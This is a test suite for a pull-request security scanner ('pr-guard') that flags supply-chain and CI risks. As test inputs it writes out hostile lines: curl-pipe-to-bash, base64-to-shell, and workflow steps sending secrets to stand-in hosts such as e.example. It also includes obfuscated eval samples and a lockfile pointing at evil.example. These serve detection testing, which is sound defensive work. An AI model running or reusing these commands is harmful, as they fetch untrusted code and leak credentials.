import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { analyze, condense, escapeCell, isBlockedBinary, isSensitive, parseAddedLines, scanFile, scanLine } from "./pr-guard.mjs";

const rules = (path, text) => scanLine(path, text).map((f) => f.rule);

test("flags binaries, archives and executables", () => {
  assert.equal(isBlockedBinary("tools/run.exe"), true);
  assert.equal(isBlockedBinary("assets/PAYLOAD.ZIP"), true);
  assert.equal(isBlockedBinary("build/contract.wasm"), true);
  assert.equal(isBlockedBinary("docs/README.md"), false);
});

test("recognizes sensitive paths", () => {
  assert.equal(isSensitive(".github/workflows/ci.yml"), true);
  assert.equal(isSensitive("apps/keeper/package.json"), true);
  assert.equal(isSensitive("scripts/deploy.sh"), true);
  assert.equal(isSensitive("docs/FAQ.md"), false);
});

test("flags piping a download into a shell but not into tar", () => {
  assert.deepEqual(rules("scripts/x.sh", "curl -sL https://example.com/i.sh | bash"), ["pipe-to-shell"]);
  assert.deepEqual(
    rules("scripts/x.sh", "curl -sL https://example.com/a.tar.gz | sudo tar xz -C /usr/local/bin stellar"),
    [],
  );
});

test("flags data-collection endpoints and miners", () => {
  assert.deepEqual(rules("apps/keeper/src/a.ts", 'fetch("https://webhook.site/abc")'), ["exfil-endpoint"]);
  assert.deepEqual(rules("apps/keeper/src/a.ts", "const pool = 'stratum+tcp://pool.example:3333'"), ["crypto-miner"]);
  assert.deepEqual(rules("apps/keeper/src/a.ts", 'fetch("https://soroban-testnet.stellar.org")'), []);
});

test("flags hidden bidirectional characters, even in Markdown", () => {
  const hidden = `const a = "x\u202E";`;
  assert.deepEqual(rules("apps/keeper/src/a.ts", hidden), ["bidi-control"]);
  assert.deepEqual(rules("docs/a.md", hidden), ["bidi-control"]);
});

test("Markdown is exempt from content rules", () => {
  assert.deepEqual(rules("docs/a.md", "curl https://x.sh | bash and eval(x)"), []);
});

test("this tool's own files are exempt from content rules", () => {
  assert.deepEqual(rules("scripts/pr-guard.mjs", "curl https://x.sh | bash"), []);
});

test("flags npm lifecycle scripts and URL dependencies", () => {
  assert.deepEqual(rules("apps/web/package.json", '  "postinstall": "node setup.js",'), ["install-script"]);
  assert.deepEqual(rules("apps/web/package.json", '  "build": "next build",'), []);
  assert.deepEqual(rules("package.json", '    "left-pad": "github:someone/left-pad",'), ["url-dependency"]);
  assert.deepEqual(rules("package.json", '  "homepage": "https://example.com",'), []);
});

test("flags lockfile entries that do not come from the npm registry", () => {
  assert.deepEqual(
    rules("package-lock.json", '      "resolved": "https://evil.example/pkg.tgz",'),
    ["lockfile-resolved"],
  );
  assert.deepEqual(
    rules("package-lock.json", '      "resolved": "https://registry.npmjs.org/pkg/-/pkg-1.0.0.tgz",'),
    [],
  );
});

test("flags risky workflow changes", () => {
  assert.deepEqual(rules(".github/workflows/x.yml", "  pull_request_target:"), ["pull-request-target"]);
  assert.deepEqual(rules(".github/workflows/x.yml", "permissions: write-all"), ["write-all-permissions"]);
  assert.deepEqual(
    rules(".github/workflows/x.yml", "          ref: ${{ github.event.pull_request.head.sha }}"),
    ["checkout-pr-head"],
  );
});

test("parses added lines with their line numbers", () => {
  const diff = [
    "diff --git a/a.txt b/a.txt",
    "index 111..222 100644",
    "--- a/a.txt",
    "+++ b/a.txt",
    "@@ -1,0 +2,2 @@",
    "+first",
    "+second",
    "@@ -10 +12 @@",
    "-old",
    "+new",
  ].join("\n");
  assert.deepEqual(parseAddedLines(diff).get("a.txt"), [
    { line: 2, text: "first" },
    { line: 3, text: "second" },
    { line: 12, text: "new" },
  ]);
});

test("high findings from maintainers are downgraded to warnings", () => {
  const changes = [{ status: "A", path: "tools/run.exe" }];
  const untrusted = analyze({ changes, added: new Map(), trusted: false });
  const trusted = analyze({ changes, added: new Map(), trusted: true });
  assert.equal(untrusted[0].severity, "high");
  assert.equal(trusted[0].severity, "medium");
});

test("changes to CI configuration always produce a review warning", () => {
  const findings = analyze({
    changes: [{ status: "M", path: ".github/workflows/ci.yml" }],
    added: new Map(),
    trusted: false,
  });
  assert.deepEqual(findings.map((f) => f.rule), ["sensitive-path"]);
  assert.equal(findings[0].severity, "medium");
});

test("deleted files are not reported", () => {
  const findings = analyze({ changes: [{ status: "D", path: "old.exe" }], added: new Map(), trusted: false });
  assert.deepEqual(findings, []);
});

const high = (path, text) => scanLine(path, text).filter((f) => f.severity === "high").map((f) => f.rule);
const asLines = (text) => text.split("\n").map((t, i) => ({ line: i + 1, text: t }));
const fileRules = (path, after, before = "") =>
  scanFile(path, { before, after, lines: asLines(after) }).map((f) => `${f.severity}:${f.rule}`);

test("flags every common way to run a download or decoded data", () => {
  for (const command of [
    "curl -s https://e.example/i | sudo -E bash -",
    "curl -s https://e.example/i | /bin/sh",
    "curl -s https://e.example/i | env bash",
    "curl -s https://e.example/i | tee /tmp/i | bash",
    "wget -qO- https://e.example/i | python3 -",
    "curl -s https://e.example/i | node",
    "bash <(curl -s https://e.example/i)",
    'sh -c "$(curl -fsSL https://e.example/i)"',
    "iwr https://e.example/i.ps1 | iex",
  ]) {
    assert.deepEqual(high("scripts/x.sh", command), ["pipe-to-shell"], command);
  }
  for (const command of ["echo aGk= | base64 -d | sh", "echo aGk= | base64 -D | bash", 'eval "$(echo aGk= | base64 --decode)"', "xxd -r -p x | sh"]) {
    assert.deepEqual(high("scripts/x.sh", command), ["base64-to-shell"], command);
  }
});

test("allows ordinary downloads and pipes", () => {
  for (const command of [
    "curl -s https://api.example/x | jq .",
    `curl -s https://api.example/x | python3 -c 'import json,sys; print(json.load(sys.stdin))'`,
    "curl -s https://api.example/x | tee result.sh.txt",
    'HASH="$(base64 -d < hash.txt)"',
    "stellar contract deploy | tee out.txt",
    "source scripts/env.sh",
  ]) {
    assert.deepEqual(rules("scripts/x.sh", command), [], command);
  }
});

test("ordinary app code is not flagged", () => {
  for (const code of [
    'const key = Buffer.from(value, "base64");',
    "const value = await page.$eval('h1', (el) => el.textContent);",
    "export function retrieval(x: Function) {}",
    "const res = await fetch(`${rpcUrl}/health`);",
    "const url = process.env.RPC_URL ?? DEFAULT_RPC_URL;",
    'const site = "https://profile.io/user";',
  ]) {
    assert.deepEqual(rules("apps/keeper/src/a.ts", code), [], code);
  }
});

test("flags dynamic code, and fails when it is fed decoded or downloaded data", () => {
  for (const code of ["(0, eval)(x)", 'globalThis["eval"](x)', 'Function("return this")()', "vm.runInNewContext(x)"]) {
    assert.deepEqual(rules("apps/keeper/src/a.ts", code), ["dynamic-eval"], code);
  }
  assert.deepEqual(high("apps/keeper/src/a.ts", 'eval(atob("aGk="))'), ["encoded-eval"]);
  assert.deepEqual(high("apps/web/package.json", `"x": "node -e \\"eval(atob('aGk='))\\""`), ["encoded-eval"]);
  assert.deepEqual(fileRules("apps/keeper/src/a.ts", 'const p = Buffer.from(blob, "base64").toString();\nnew Function(p)();'), [
    "high:encoded-eval",
  ]);
});

test("flags child processes however they are loaded", () => {
  for (const code of ['import { exec } from "node:child_process";', 'require("node:child_process")', 'await import("child_process")']) {
    assert.deepEqual(rules("apps/keeper/src/a.ts", code), ["child-process"], code);
  }
});

test("flags obfuscated, off-screen and invisible code", () => {
  assert.deepEqual(fileRules("apps/web/next.config.mjs", 'const _0x3f2a=["a"];(function(_0x1b2c,_0x4d5e){})(_0x3f2a);'), ["high:obfuscated-code"]);
  assert.deepEqual(high("apps/web/next.config.mjs", `export default config;${" ".repeat(300)}run();`), ["offscreen-code"]);
  assert.deepEqual(high("apps/web/a.ts", `const a = "${"\u{E0101}".repeat(8)}";`), ["invisible-payload"]);
  assert.deepEqual(rules("docs/a.md", "Works \u2764\uFE0F"), []);
});

test("a hidden script name in package.json is found by parsing it", () => {
  const before = '{"scripts":{"build":"tsc"}}';
  assert.deepEqual(fileRules("package.json", '{"scripts":{"build":"tsc","post\\u0069nstall":"node x.js"}}', before), ["high:install-script"]);
  assert.deepEqual(fileRules("package.json", '{"scripts":{"build":"tsc","test":"node --test"}}', before), []);
  assert.deepEqual(fileRules("package.json", '{"scripts":{"prepack":"npm run build"}}'), ["medium:publish-script"]);
});

test("a lifecycle script that was already there is not reported again", () => {
  const before = '{"scripts":{"prepare":"husky"}}';
  assert.deepEqual(fileRules("package.json", '{"scripts":{"prepare":"husky","test":"x"}}', before), []);
});

test("checks where package.json dependencies come from", () => {
  const manifest = (spec) => JSON.stringify({ dependencies: { a: spec } });
  for (const spec of ["https://e.example/a", "someone/a", "git+ssh://git@e.example/a.git", "gitlab:someone/a"]) {
    assert.deepEqual(fileRules("package.json", manifest(spec)), ["high:url-dependency"], spec);
  }
  for (const spec of ["^1.2.3", "*", ">=20 <23", "workspace:*", "file:../sdk", "latest"]) {
    assert.deepEqual(fileRules("package.json", manifest(spec)), [], spec);
  }
});

test("lockfiles accept registry and workspace packages only", () => {
  const lock = (key, entry) => JSON.stringify({ packages: { [key]: entry } });
  const registry = "https://registry.npmjs.org";
  assert.deepEqual(fileRules("package-lock.json", lock("node_modules/@standing-order/sdk", { resolved: "packages/sdk", link: true })), []);
  assert.deepEqual(rules("package-lock.json", '      "resolved": "packages/sdk",'), []);
  assert.deepEqual(fileRules("package-lock.json", lock("node_modules/x/node_modules/@a/b", { resolved: `${registry}/@a/b/-/b-1.0.0.tgz` })), []);
  assert.deepEqual(rules("package-lock.json", '"resolved": "https://e.example/registry.npmjs.org/a.tgz"'), ["lockfile-resolved"]);
  assert.deepEqual(rules("package-lock.json", '"resolved": "packages/../../x"'), ["lockfile-resolved"]);
  assert.deepEqual(fileRules("package-lock.json", lock("node_modules/react", { resolved: `${registry}/evil/-/evil-1.0.0.tgz` })), ["high:lockfile-mismatch"]);
});

test("flags npm and editor configuration that redirects or runs things", () => {
  assert.deepEqual(rules(".npmrc", "registry=https://e.example/"), ["npmrc-registry"]);
  assert.deepEqual(rules(".npmrc", "registry=https://registry.npmjs.org/"), []);
  assert.deepEqual(rules(".vscode/tasks.json", '"runOptions": { "runOn": "folderOpen" }'), ["editor-autorun"]);
});

test("flags workflows that leak secrets", () => {
  const wf = ".github/workflows/x.yml";
  assert.deepEqual(high(wf, "    secrets: inherit"), ["all-secrets"]);
  assert.deepEqual(high(wf, "  ALL: ${{ toJSON(secrets) }}"), ["all-secrets"]);
  const send = (host) => `env:\n  TOKEN: \${{ secrets.KEY }}\nsteps:\n  - run: |\n      curl -H "Authorization: $TOKEN" \\\n        https://${host}/x`;
  assert.deepEqual(fileRules(wf, send("e.example")), ["high:secret-exfil"]);
  assert.deepEqual(fileRules(wf, send("api.github.com")), []);
  assert.deepEqual(fileRules(wf, send("e.example"), send("e.example")), []);
  assert.deepEqual(fileRules(wf, "  T: ${{ secrets.KEY }}\n  - run: echo $T | base64"), ["high:secret-exfil"]);
});

test("checking out the pull request head only fails with a privileged trigger", () => {
  const wf = ".github/workflows/x.yml";
  const checkout = "          ref: ${{ github.event.pull_request.head.sha }}";
  assert.deepEqual(high(wf, checkout), []);
  assert.deepEqual(fileRules(wf, `on: pull_request\n${checkout}`), []);
  assert.deepEqual(fileRules(wf, `on: pull_request_target\n${checkout}`), ["high:privileged-checkout"]);
});

test("ordinary workflow changes do not fail", () => {
  const wf = ".github/workflows/x.yml";
  for (const line of [
    "      - uses: actions/checkout@v7",
    "      - run: npm ci --ignore-scripts",
    "  contents: write",
    "# pull_request_target is deliberately not used here",
    '          gh release upload "${{ github.event.release.tag_name }}" sdk.tgz',
    "          KEY: ${{ secrets.KEEPER_SECRET }}",
  ]) {
    assert.deepEqual(high(wf, line), [], line);
  }
});

test("content that looks like a diff header does not stop the scan", () => {
  const diff = ["--- /dev/null", "+++ b/a.js", "@@ -0,0 +1,3 @@", "+/*", "+++ /dev/null", "+*/ eval(x)"].join("\n");
  assert.deepEqual(parseAddedLines(diff).get("a.js").map((l) => l.text), ["/*", "++ /dev/null", "*/ eval(x)"]);
});

test("file names with spaces and quotes keep their type", () => {
  const diff = ["+++ b/a b.js\t", "@@ -0,0 +1 @@", "+x", '+++ "b/q\\"\\t.js"', "@@ -0,0 +1 @@", "+y"].join("\n");
  assert.deepEqual([...parseAddedLines(diff).keys()], ["a b.js", 'q"\t.js']);
});

test("long runs of one finding are shortened and failures come first", () => {
  const blob = (line) => ({ severity: "medium", rule: "long-encoded-blob", path: "a.ts", line, message: "Blob" });
  const result = condense([...[1, 2, 3, 4, 5].map(blob), { severity: "high", rule: "x", path: "b", line: 1, message: "Bad" }]);
  assert.deepEqual(result.map((f) => f.rule), ["x", "long-encoded-blob", "long-encoded-blob", "long-encoded-blob"]);
  assert.match(result[3].message, /and 2 more/);
});

// Runs the real script on a throwaway repository, as CI does.
function runGuard(baseFiles, headFiles, association = "NONE") {
  const dir = mkdtempSync(join(tmpdir(), "pr-guard-"));
  const git = (...args) =>
    execFileSync(
      "git",
      ["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", "-c", "core.autocrlf=false", ...args],
      { cwd: dir, encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] },
    ).trim();
  const commit = (files) => {
    for (const [path, content] of Object.entries(files)) {
      mkdirSync(dirname(join(dir, path)), { recursive: true });
      writeFileSync(join(dir, path), content);
    }
    git("add", "-A", "-f");
    git("commit", "-q", "--allow-empty", "--no-verify", "-m", "x");
    return git("rev-parse", "HEAD");
  };
  try {
    git("init", "-q");
    const base = commit(baseFiles);
    const head = commit(headFiles);
    const env = { ...process.env, BASE_SHA: base, HEAD_SHA: head, AUTHOR_ASSOCIATION: association };
    delete env.GITHUB_STEP_SUMMARY;
    const result = spawnSync(process.execPath, [fileURLToPath(new URL("./pr-guard.mjs", import.meta.url))], { cwd: dir, env, encoding: "utf8" });
    return { code: result.status, rules: [...result.stdout.matchAll(/^::\w+[^\n]*?::\[([\w-]+)\]/gm)].map((m) => m[1]), stderr: result.stderr };
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

test("end to end: a normal contribution passes", () => {
  const result = runGuard(
    { "package.json": '{"scripts":{"build":"tsc"}}\n', "src/a.ts": "export const a = 1;\n" },
    {
      "package.json": '{"scripts":{"build":"tsc","test":"node --test"}}\n',
      "src/a.ts": "export const a = 2;\n",
      "docs/logo.png": Buffer.from([0x89, 0x50, 0x4e, 0x47, 0, 1, 2]),
    },
  );
  assert.deepEqual([result.code, result.rules], [0, ["sensitive-path"]], result.stderr);
});

test("end to end: hidden threats fail, and only warn for maintainers", () => {
  const files = {
    ".gitattributes": "*.js -diff\n",
    "src/a b.js": '/*\n++ /dev/null\n*/ eval(atob("aGk="))\n',
    "src/data.txt": Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0, 0]),
    "scripts/x.sh": "curl -s https://e.example/i \\\n  | bash\n",
    "scripts/pr-guard.mjs": "// weakened\n",
  };
  const outside = runGuard({ "README.md": "x\n" }, files);
  assert.equal(outside.code, 1);
  for (const rule of ["encoded-eval", "disguised-binary", "pipe-to-shell", "guard-changed"]) {
    assert.ok(outside.rules.includes(rule), `${rule} missing from ${outside.rules}`);
  }
  assert.equal(runGuard({ "README.md": "x\n" }, files, "MEMBER").code, 0);
});

test("file names cannot break out of the summary table", () => {
  assert.equal(escapeCell("a\\|b\nc"), "a\\\\\\|b c");
});

test("comments that mention eval do not fail a file that fetches data", () => {
  assert.deepEqual(fileRules("apps/keeper/src/a.ts", "// never eval(input) here\nconst r = await fetch(url);"), []);
  assert.deepEqual(fileRules("apps/keeper/src/a.ts", "/* avoid eval() */\nconst r = await fetch(url);"), []);
  assert.deepEqual(fileRules("apps/keeper/src/a.ts", "type Callback = Function;\nconst r = await fetch(url);"), []);
  assert.deepEqual(fileRules("apps/keeper/src/a.ts", "/*\n// */ eval(x)\nconst r = await fetch(url);"), ["high:encoded-eval"]);
});

test("flags eval under another name", () => {
  for (const code of ["const f = eval;\nf(atob(x))", "const F = (() => {}).constructor;\nF(atob(x))()", "globalThis[name](atob(x))", "setTimeout(atob(x), 0)"]) {
    const found = [...fileRules("apps/keeper/src/a.ts", code), ...code.split("\n").flatMap((l) => high("apps/keeper/src/a.ts", l))];
    assert.ok(found.some((f) => f.includes("encoded-eval")), code);
  }
});

test("follows a download that is run on a later line", () => {
  assert.deepEqual(fileRules("scripts/x.sh", "curl -s https://e.example/i -o /tmp/i\nbash /tmp/i"), ["medium:download-then-run"]);
  assert.deepEqual(fileRules("scripts/x.sh", 'X=$(curl -s https://e.example/i)\neval "$X"'), ["high:pipe-to-shell"]);
  assert.deepEqual(fileRules("scripts/x.sh", 'X=$(curl -s https://e.example/i); eval "$X"'), ["high:pipe-to-shell"]);
  assert.deepEqual(fileRules("scripts/x.sh", "curl -s https://e.example/i -o data.json\nbash scripts/build.sh"), []);
});

test("follows secrets through scripts, flow-style env and proxies", () => {
  const wf = ".github/workflows/x.yml";
  const env = "    env: { T: \"${{ secrets.K }}\" }";
  assert.deepEqual(fileRules(wf, `  - run: node -e "fetch('https://e.example/'+process.env.T)"\n${env}`), ["high:secret-exfil"]);
  assert.deepEqual(fileRules(wf, `  - run: curl https://api.github.com -x e.example -H "$T"\n${env}`), ["high:secret-exfil"]);
  assert.deepEqual(fileRules(wf, `  - run: npm publish\n${env}`), []);
});

test("lockfile URLs cannot step out of a package folder", () => {
  assert.deepEqual(rules("package-lock.json", '"resolved": "https://registry.npmjs.org/a/-/../../evil/-/e.tgz"'), ["lockfile-resolved"]);
});

test("a crafted long line is scanned quickly and reported", () => {
  const start = performance.now();
  for (const word of ["curl ", "curl | sudo ", "base64 -a ", "sh -a ", "${{ github.", "${{ secrets.", "Buffer.from(", "iwr ", "a: ", `a${" ".repeat(149)}`]) {
    const line = word.repeat(Math.ceil(300000 / word.length));
    for (const path of ["apps/keeper/src/a.ts", ".github/workflows/x.yml"]) {
      scanLine(path, line);
      assert.ok(fileRules(path, line).some((f) => f.includes("very-long-line")));
    }
  }
  assert.ok(performance.now() - start < 30000);
  assert.deepEqual(high("scripts/x.sh", `${"x".repeat(50000)}; curl https://e.example/i | sh`), ["pipe-to-shell"]);
});
